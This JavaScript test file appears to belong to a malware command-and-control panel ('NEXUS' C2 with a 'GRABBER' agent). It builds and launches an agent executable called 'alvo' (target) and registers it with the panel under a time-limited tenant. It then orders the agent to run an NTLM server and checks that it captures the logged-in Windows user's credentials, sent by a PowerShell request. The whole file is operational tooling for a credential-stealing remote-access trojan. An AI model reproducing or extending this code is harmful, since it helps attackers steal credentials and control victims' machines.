// language: JavaScript (ESM), file: painel/tools/test-ntlm-server.mjs
// Servidor NTLM validador: PowerShell com credencial do usuário autentica.

import { spawn, spawnSync } from 'node:child_process';
import net from 'node:net';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8830 + Math.floor(Math.random() * 9);
const SERVIDOR = 8880 + Math.floor(Math.random() * 9);
const TOKEN = 'ns' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-ns-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));
async function esperar_porta(porta, limite = 25000) {
  const inicio = Date.now();
  while (Date.now() - inicio < limite) {
    const abriu = await new Promise((resolve) => {
      const s = net.connect(porta, '127.0.0.1');
      s.once('connect', () => { s.destroy(); resolve(true); });
      s.once('error', () => { s.destroy(); resolve(false); });
    });
    if (abriu) return true;
    await esperar(200);
  }
  return false;
}

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'NTLMServer', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    const pedido = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'ntlm_server', payload: { port: SERVIDOR, timeout_ms: 25000 } }),
    });
    const rid = pedido.corpo && pedido.corpo.request_id;
    // O servidor SSPI aceita uma conexao por rodada; uma sonda de porta vazia
    // e ignorada, mas o teste nao precisa sondar: espera o proximo heartbeat
    // (2 s com jitter) e roda o PowerShell uma vez.
    await esperar(6000);
    const ps = spawnSync('powershell', ['-NoProfile', '-Command',
      `try { (Invoke-WebRequest -UseDefaultCredentials -Uri http://127.0.0.1:${SERVIDOR}/ -UseBasicParsing -TimeoutSec 15).Content } catch { 'ERRO: ' + $_.Exception.Message }`],
      { encoding: 'utf8', timeout: 25000 });
    const corpo = (ps.stdout || '').trim();
    let resultado = null;
    for (let i = 0; i < 60 && rid; i += 1) {
      await esperar(500);
      const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
      if (r.corpo && r.corpo.pending === false) { resultado = r.corpo; break; }
    }
    check('servidor respondeu', Boolean(resultado && resultado.ok), resultado ? JSON.stringify(resultado).slice(0, 140) : 'sem resposta');
    check('cliente recebeu 200', corpo.startsWith('auth='), corpo.slice(0, 60) || 'sem corpo');
    check('usuário autenticado é o do processo', Boolean(resultado && String(resultado.user || '').toLowerCase().includes(
      (process.env.USERNAME || '').toLowerCase())), resultado ? resultado.user : '');
    try { alvo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
